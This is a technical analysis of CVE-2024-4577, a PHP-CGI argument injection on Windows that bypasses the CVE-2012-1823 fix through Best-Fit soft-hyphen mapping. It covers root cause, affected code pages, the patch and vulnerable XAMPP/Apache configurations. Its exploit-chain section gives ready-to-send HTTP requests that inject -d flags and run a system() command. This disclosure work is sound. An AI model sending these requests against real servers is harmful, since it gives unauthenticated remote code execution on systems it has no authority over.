# CVE-2024-4577: Technical Analysis

## Overview

| Field | Value |
|-------|-------|
| **CVE ID** | CVE-2024-4577 |
| **CVSS Score** | 9.8 (Critical) |
| **CWE** | CWE-78 (OS Command Injection) |
| **Discoverer** | Orange Tsai (DEVCORE) |
| **Disclosed** | 2024-06-06 |
| **Affected** | PHP on Windows in CGI mode |
| **Fixed in** | PHP 8.3.8, 8.2.20, 8.1.29 |

## Root Cause

CVE-2024-4577 is a bypass of the 12-year-old fix for CVE-2012-1823. The root cause lies in the interaction between PHP's input sanitization and Windows' "Best-Fit" character mapping.

### CVE-2012-1823 (The Original Bug)

When PHP runs in CGI mode, the web server passes query string content to `php-cgi` as command-line arguments. Without any `=` sign in the query string, PHP-CGI interprets the content as CLI flags.

An attacker could send:

```
GET /index.php?-d+allow_url_include=1+-d+auto_prepend_file=php://input HTTP/1.1
```

The 2012 fix added a sanitizer that rejects query strings containing a hyphen (`0x2D`) when no `=` precedes it.

### The Bypass: Windows Best-Fit Character Mapping

Windows performs "Best-Fit" character mapping during Unicode-to-ANSI conversion via `WideCharToMultiByte()`. This lossy conversion maps Unicode characters to their closest ASCII equivalents.

The critical mapping:

```
U+00AD (SOFT HYPHEN, byte 0xAD) → U+002D (HYPHEN-MINUS, byte 0x2D)
```

**The sequence of events:**

1. Attacker sends `%AD` in the URL (URL-encoded soft hyphen)
2. Apache URL-decodes it to byte `0xAD`
3. PHP's CVE-2012-1823 sanitizer checks for `0x2D` → **sees `0xAD`, considers it harmless**
4. Windows Best-Fit conversion runs → **converts `0xAD` to `0x2D`**
5. PHP-CGI interprets the result as a hyphen → **CLI flag injection succeeds**

### Affected Windows Code Pages

| Code Page | Language | Character → 0x2D |
|-----------|----------|-------------------|
| 932 | Japanese (Shift-JIS) | 0xAD, 0x2013, 0xFF0D |
| 936 | Chinese Simplified (GBK) | 0xAD, 0x2010, 0x2011, 0x2012, 0xFF0D |
| 950 | Chinese Traditional (Big5) | 0xAD, 0x2010, 0x2011, 0xFE58, 0xFF0D |
| 1252 | Western European | 0xAD |

## Exploit Chain

### Step 1: Inject PHP CLI Flags

The attacker crafts a POST request with `%AD` replacing the hyphen:

```http
POST /php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

<?php system('whoami'); ?>
```

### Step 2: PHP-CGI Interprets Flags

After Best-Fit conversion, PHP-CGI receives:

```
-d allow_url_include=1 -d auto_prepend_file=php://input
```

This tells PHP to:
- Enable remote file inclusion (`allow_url_include=1`)
- Execute the POST body as PHP code before the requested script (`auto_prepend_file=php://input`)

### Step 3: Arbitrary Code Execution

The POST body `<?php system('whoami'); ?>` is executed as PHP code on the server, achieving **unauthenticated Remote Code Execution (RCE)**.

## Hex Dump Analysis

```
Attacker sends (URL-encoded):  %AD d + a l l o w _ u r l ...
URL-decoded bytes:              AD 64 20 61 6C 6C 6F 77 5F 75 72 6C ...
                                ^^
                            Soft Hyphen (passes PHP filter)

After Windows Best-Fit:         2D 64 20 61 6C 6C 6F 77 5F 75 72 6C ...
                                ^^
                            Hyphen-Minus (interpreted as CLI flag)
```

## The Patch

PHP 8.3.8/8.2.20/8.1.29 extended the sanitizer to check for a broader range of characters, not just `0x2D`. The patch rejects query strings containing any character in the Best-Fit mapping table that could be converted to a hyphen.

## Vulnerable Configurations

### Apache + PHP-CGI (all)

```apache
Action application/x-httpd-php-cgi "/php-cgi/php-cgi.exe"
SetHandler application/x-httpd-php-cgi
```

### XAMPP Default (ScriptAlias)

```apache
ScriptAlias /php-cgi/ "C:/xampp/php/"
```

**All XAMPP for Windows installations are vulnerable by default.**

### Not Affected

- PHP with mod_php (Apache module)
- PHP-FPM (FastCGI Process Manager)
- PHP on Linux/macOS (no Best-Fit mapping)

## References

- [DEVCORE Advisory](https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/)
- [watchTowr Labs Analysis](https://labs.watchtowr.com/no-way-php-strikes-again-cve-2024-4577/)
- [NIST NVD Entry](https://nvd.nist.gov/vuln/detail/CVE-2024-4577)
- [PHP Changelog](https://www.php.net/ChangeLog-8.php)
